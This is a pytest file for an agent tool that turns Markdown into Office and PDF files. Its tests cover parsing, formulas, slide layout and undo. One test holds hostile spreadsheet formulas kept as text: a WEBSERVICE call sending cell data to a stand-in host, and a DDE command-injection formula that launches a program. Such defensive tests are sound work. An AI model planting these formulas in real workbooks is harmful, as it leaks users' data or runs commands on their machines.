"""write_file makes real Word, Excel, PowerPoint and PDF files out of Markdown.

Office opens a file with one wrong part in it as "damaged", and says no more. What can be checked
without Office is checked here: every part is XML, is listed, and names only parts that exist. The
files were held against the official schemas and opened in LibreOffice when this was written.
"""

from __future__ import annotations

import posixpath
import re
import xml.etree.ElementTree as ET
import zipfile
from pathlib import Path

import pytest

from cagentic import documents, fonts, made_files, make_pptx, make_xlsx, marked_text, steps
from cagentic.formulas import Book, Unknown, Wrong
from cagentic.state import AppState
from cagentic.tools import ToolContext, dispatch, preview_change, revert_edits

has_font = pytest.mark.skipif(not fonts.candidates(""), reason="no TrueType font on this computer")

REPORT = """# Trip to İstanbul

A plan for **five days**, with a [map](https://example.com/?a=1&b=2) & a <tag>.

## Days
1. Arrive
   - Take the ferry
2. Museums

Then again:

1. One

| Item | Price |
|:---|---:|
| Flight | $820.00 |

```
print("hi")
```

> A quote

Kind regards,
Mete
"""
BUDGET = """## Monthly
| Item | Qty | Price | Total |
|---|---|---|---|
| Rent | 1 | $1,200.00 | =B2*C2 |
| Food | 4 | $85.50 | =B3*C3 |
| **Total** | | | =SUM(D2:D3) |
"""


@pytest.fixture()
def ctx(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> ToolContext:
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "config"))
    root = (tmp_path / "work").resolve()
    root.mkdir()
    return ToolContext(root=root, state=AppState(workspace=root, home=root), read_cache={})


def write(ctx: ToolContext, name: str, content: object) -> str:
    return dispatch("write_file", {"path": name, "content": content}, ctx)


def parts(path: Path) -> dict[str, ET.Element]:
    """The parts of an Office file, after a look at whether they fit together."""
    with zipfile.ZipFile(path) as zf:
        assert zf.testzip() is None
        found = {name: ET.fromstring(zf.read(name)) for name in zf.namelist()}
    listed = {el.get("PartName") for el in found["[Content_Types].xml"] if el.get("PartName")}
    assert listed == {f"/{n}" for n in found if not n.endswith(".rels") and n[0] != "["}
    for name, root in found.items():
        if not name.endswith(".rels"):
            continue
        source = name.replace("_rels/", "").removesuffix(".rels")
        ids = {rel.get("Id") for rel in root}
        assert len(ids) == len(root)
        for rel in root:
            if rel.get("TargetMode") != "External":
                assert rel.get("Target", "").lstrip("/") in found, (name, rel.attrib)
        if source in found:
            used = {
                value
                for el in found[source].iter()
                for key, value in el.attrib.items()
                if key.startswith("{http://schemas.openxmlformats.org/officeDocument/2006/rel")
            }
            assert used <= ids, posixpath.basename(source)
    return found


def text_in(root: ET.Element, tag: str = "t") -> str:
    return "".join(el.text or "" for el in root.iter() if el.tag.endswith("}" + tag))


# ----------------------------------------------------------------- the four kinds --


def test_a_word_document_has_words_own_styles_and_lists_that_count_for_themselves(ctx):
    assert write(ctx, "trip.docx", REPORT).startswith("OK: wrote trip.docx  (")
    found = parts(ctx.root / "trip.docx")
    body = ET.tostring(found["word/document.xml"], encoding="unicode")
    assert re.findall(r'pStyle \w+:val="(\w+)"', body)[:3] == ["Title", "Heading1", "ListParagraph"]
    assert "İstanbul" in body and "&amp; a &lt;tag&gt;" in body
    lists = re.findall(r'numId \w+:val="(\d+)"', body)
    assert lists == ["1", "2", "1", "3"]  # the second numbered list doesn't go on with 3
    assert "Kind regards,</" in body.replace("ns0:t>", ">")  # the line ends there, as written


def test_a_deck_has_a_slide_for_each_heading_and_keeps_the_notes_off_it(ctx):
    deck = (
        "# Volcanoes\nHow they form\n\n## Slide 2: What\n- Magma\n  - Gas\n\nNotes: Show Etna.\n\n"
        "---\n\n## Kinds\n| A | B |\n|---|---|\n| 1 | 2 |\n"
    )
    assert write(ctx, "v.pptx", deck) == "OK: wrote v.pptx  (3 slides)"
    found = parts(ctx.root / "v.pptx")
    assert text_in(found["ppt/slides/slide2.xml"]) == "WhatMagmaGas2"  # and its number
    assert text_in(found["ppt/notesSlides/notesSlide2.xml"]) == "Show Etna."
    shown = documents.extract_text(ctx.root / "v.pptx")
    assert shown.startswith("[slide 1 of 3]\nVolcanoes\nHow they form\n[slide 2 of 3]")


def test_what_does_not_fit_on_a_slide_goes_on_to_the_next_one():
    long = "## Much\n" + "\n".join(f"- Point {n} with some words behind it" for n in range(40))
    _, about, notes = make_pptx.make(long, "t", True)
    assert int(about.split()[0]) > 1 and "Shorter slides" in notes[0]
    table = "## T\n| A |\n|---|\n" + "| x |\n" * 60
    assert int(make_pptx.make(table, "t", True)[1].split()[0]) > 2


def test_a_workbook_knows_numbers_dates_and_what_its_formulas_come_to(ctx):
    out = write(ctx, "b.xlsx", BUDGET)
    assert out.startswith("OK: wrote b.xlsx  (3 rows)")
    assert "D4 = $1,542.00" in out  # so the model says the right sum
    found = parts(ctx.root / "b.xlsx")
    cells = {c.get("r"): c for c in found["xl/worksheets/sheet1.xml"].iter() if c.get("r")}
    assert text_in(cells["D4"], "f") == "SUM(D2:D3)" and text_in(cells["D4"], "v") == "1542"
    assert documents.extract_text(ctx.root / "b.xlsx").endswith(
        "Total\t\t\t1542\n[formulas: D2:D3 =B2*C2; D4 =SUM(D2:D3)]"
    )


@pytest.mark.parametrize(
    "written, value, look",
    [
        ("1,234.50", 1234.5, "#,##0.00"),
        ("$5", 5.0, '"$"#,##0'),
        ("-3", -3.0, "General"),
        ("12.5%", 0.125, "0.0%"),
        ("1.234,50 €", 1234.5, '#,##0.00 "€"'),
        ("2027-01-31", 46418.0, "yyyy\\-mm\\-dd"),
        ("00921", "00921", "General"),  # a ZIP code
        ("4111111111111111", "4111111111111111", "General"),  # Excel would end it with a 0
        ("1/2/2027", "1/2/2027", "General"),  # January or February, nobody can tell
        ("3 apples", "3 apples", "General"),
    ],
)
def test_a_cell_is_what_it_looks_like(written, value, look):
    cell = make_xlsx._cell(written)
    assert (cell.value, cell.look) == (value, look)


def test_a_formula_that_reaches_out_of_the_workbook_stays_text():
    for bad in ('=WEBSERVICE("http://x/"&A1)', "=cmd|'/c calc'!A0", "=[other.xlsx]S!A1"):
        cell = make_xlsx._cell(bad)
        assert not cell.formula and cell.value == bad
    assert make_xlsx._cell("=SUM(A1;B2)").formula == "=SUM(A1,B2)"  # as typed in Germany
    assert make_xlsx._cell("=B2*C2*D2").formula == "=B2*C2*D2"  # no italics in there


def test_a_formula_with_an_error_is_told_to_the_model():
    _, _, notes = make_xlsx.make("| A | B |\n|---|---|\n| x | =1/0 |\n| y | =B3 |\n")
    assert "B2 =1/0 gives #DIV/0!" in notes[0] and "B3 =B3 refers to itself" in notes[0]


def test_tables_get_a_sheet_each_with_a_name_excel_takes():
    sheets = make_xlsx._sheets(
        "## Q1/Q2: [all]\n| a |\n|---|\n| 1 |\n\n| a |\n|---|\n| 2 |\n\n## History\n| a |\n|---|\n| 3 |"
    )
    assert [s.name for s in sheets] == ["Q1 Q2 all", "Q1 Q2 all 2", "History 1"]


@pytest.mark.parametrize(
    "content",
    [
        "Name;Age\nAda;36\n",
        [["Name", "Age"], ["Ada", 36]],
        '[{"Name": "Ada", "Age": 36}]',
        {"Sheet1": [["Name", "Age"], ["Ada", 36]]},
        {"sheets": [{"name": "Sheet1", "rows": [["Name", "Age"], ["Ada", 36]]}]},
        "```csv\nName,Age\nAda,36\n```",
    ],
)
def test_a_table_may_come_in_the_ways_models_send_one(ctx, content):
    assert write(ctx, "t.xlsx", content).startswith("OK"), content
    assert documents.extract_text(ctx.root / "t.xlsx").endswith("Name\tAge\nAda\t36")


@has_font
def test_a_pdf_can_be_searched_and_has_every_letter(ctx):
    pytest.importorskip("pypdf")
    out = write(ctx, "trip.pdf", REPORT)
    assert out == "OK: wrote trip.pdf  (1 page)"
    text = documents.extract_text(ctx.root / "trip.pdf")
    assert "Trip to İstanbul" in text and "Kind regards,\nMete" in text and "$820.00" in text


@has_font
def test_a_long_pdf_repeats_the_heading_of_its_table(ctx):
    pytest.importorskip("pypdf")
    rows = "".join(f"| row {n} | {n} |\n" for n in range(90))
    write(ctx, "long.pdf", f"| Name | Number |\n|---|---|\n{rows}")
    text = documents.extract_text(ctx.root / "long.pdf")
    assert text.count("Name") == text.count("[page ") > 1 and "row 89" in text


@has_font
def test_letters_a_pdf_cannot_set_are_refused_with_a_way_out(ctx):
    out = write(ctx, "a.pdf", "# مرحبا\n")
    assert out.startswith("ERROR") and ".docx" in out and not (ctx.root / "a.pdf").exists()
    assert write(ctx, "a.docx", "# مرحبا\n").startswith("OK")
    assert b"w:bidi" in zipfile.ZipFile(ctx.root / "a.docx").read("word/document.xml")


# --------------------------------------------------------- as one of the file tools --


def test_what_was_made_is_read_and_changed_as_the_text_it_was_made_from(ctx):
    write(ctx, "trip.docx", REPORT)
    shown = dispatch("read_file", {"path": "trip.docx"}, ctx)
    assert "# Trip to İstanbul" in shown and "edit_file" in shown.split("\n")[0]
    args = {"path": "trip.docx", "old_string": "five days", "new_string": "six days"}
    assert preview_change("edit_file", args, ctx.root)[2] == REPORT.replace("five days", "six days")
    assert dispatch("edit_file", args, ctx).startswith("OK: edited trip.docx  (")
    assert "six days" in documents.extract_text(ctx.root / "trip.docx")


def test_reading_a_workbook_it_made_shows_the_sums(ctx):
    write(ctx, "b.xlsx", BUDGET)
    shown = dispatch("read_file", {"path": "b.xlsx"}, ctx)
    assert "=SUM(D2:D3)" in shown and "D4 = $1,542.00" in shown.split("\n")[-1]


def test_a_file_that_another_program_saved_is_not_written_over(ctx):
    write(ctx, "b.xlsx", BUDGET)
    path = ctx.root / "b.xlsx"
    with zipfile.ZipFile(path) as zf:
        held = {name: zf.read(name) for name in zf.namelist()}
    held["docProps/app.xml"] = held["docProps/app.xml"].replace(b"Cagentic", b"Microsoft Excel")
    with zipfile.ZipFile(path, "w") as zf:
        for name, data in held.items():
            zf.writestr(name, data)
    before = path.read_bytes()
    dispatch("read_file", {"path": "b.xlsx"}, ctx)
    out = write(ctx, "b.xlsx", BUDGET)
    assert out.startswith("ERROR") and "another .xlsx" in out and path.read_bytes() == before


def test_a_file_made_here_long_ago_can_still_be_replaced(ctx, monkeypatch):
    write(ctx, "trip.docx", REPORT)
    monkeypatch.setattr(made_files, "source", lambda path: None)
    assert write(ctx, "trip.docx", "# New\n").startswith("OK")


def test_undo_brings_back_the_very_file(ctx):
    path = ctx.root / "trip.docx"
    write(ctx, "trip.docx", REPORT)
    first = path.read_bytes()
    write(ctx, "trip.docx", "# Another\n")
    history = ctx.state.edit_history
    assert revert_edits([history[-1]]) == (1, []) and path.read_bytes() == first
    path.write_bytes(first + b"x")
    assert revert_edits([history[0]])[0] == 0  # somebody has changed it
    path.write_bytes(first)
    assert revert_edits([history[0]]) == (1, []) and not path.exists()


@pytest.mark.parametrize(
    "name, content, says",
    [
        ("a.xlsx", "Just a sentence, with a comma.", "no table"),
        ("a.docx", "<html><body>Hi</body></html>", "Markdown"),
        ("a.pptx", "  \n", "nothing"),
    ],
)
def test_what_cannot_be_made_is_said_before_anybody_is_asked(ctx, name, content, says):
    from cagentic.tools import change_problem

    args = {"path": name, "content": content}
    assert says in change_problem("write_file", args, ctx)
    assert write(ctx, name, content).startswith("ERROR") and not (ctx.root / name).exists()


def test_the_step_in_the_chat_says_how_long_it_is_and_shows_it_as_a_document():
    step = steps.told(
        "write_file",
        {"path": "v.pptx", "content": "# Hi"},
        "OK: wrote v.pptx  (3 slides)\nNOTE: something for the model",
        "v.pptx",
    )
    assert (step["step"], step["outcome"]) == ("Wrote", "3 slides")
    assert step["body"]["markdown"] and step["body"]["opens"] and step["body"]["wrote"]


# ------------------------------------------------------------- the pieces underneath --


def test_markdown_is_read_the_way_it_is_meant():
    found = marked_text.blocks(
        "One line that is long enough to have been broken by the width of a window\nand goes on.\n"
        "Short\nlines\n\n* a\n    * b\n* c\n\n`x|y` stays | text\n"
    )
    assert marked_text.plain(found[0].runs) == (
        "One line that is long enough to have been broken by the width of a window and goes on.\n"
        "Short\nlines"
    )
    assert [(b.kind, b.level) for b in found[1:]] == [
        ("item", 0), ("item", 1), ("item", 0), ("text", 0)
    ]  # fmt: skip
    assert marked_text.cells(r"| a \| b | `c|d` | =IF(A1=\"x\",1,2) |")[:2] == ["a | b", "`c|d`"]
    assert marked_text.plain(marked_text.inline("2 * 3 * 4 and snake_case_name")) == (
        "2 * 3 * 4 and snake_case_name"
    )


def test_a_link_to_somewhere_on_the_network_is_no_link(ctx):
    write(ctx, "a.docx", "[open](file://server/share) and [this](https://ok.example)")
    rels = zipfile.ZipFile(ctx.root / "a.docx").read("word/_rels/document.xml.rels").decode()
    assert "file:" not in rels and "https://ok.example" in rels
    assert "file://server/share" in documents.extract_text(ctx.root / "a.docx")


@pytest.mark.parametrize(
    "formula, result",
    [
        ("=B2*C2+1", 8.0),
        ("=-2^2", 4.0),
        ('=SUMIF(A2:A3,"food",C2:C3)', 3.5),
        ("=IF(B2=0,1/0,C2/B2)", 1.75),
        ("=IFERROR(1/0,7)", 7.0),
        ("=ROUND(1.005,2)", 1.01),
        ("=SUM(C:C)", 903.5),
        ('=COUNTIF(C2:C3,">5")', 1.0),
        ('=A2&" "&B2', "Food 2"),
        ("=AVERAGE(B2:B3)*10%", 0.15),
        ("=D9", Unknown),
        ("=VLOOKUP(1,A1:B2,2)", Unknown),
        ("=A2+1", Wrong),
    ],
)
def test_formulas_come_to_what_excel_says(formula, result):
    cells = {(2, 1): "Food", (2, 2): 2.0, (2, 3): 3.5, (3, 1): "Rent", (3, 2): 1.0, (3, 3): 900.0}
    book = Book({"S": cells}, {("S", 9, 4): formula})
    if isinstance(result, type):
        with pytest.raises(result):
            book.value("S", 9, 4)
    else:
        assert book.value("S", 9, 4) == pytest.approx(result)
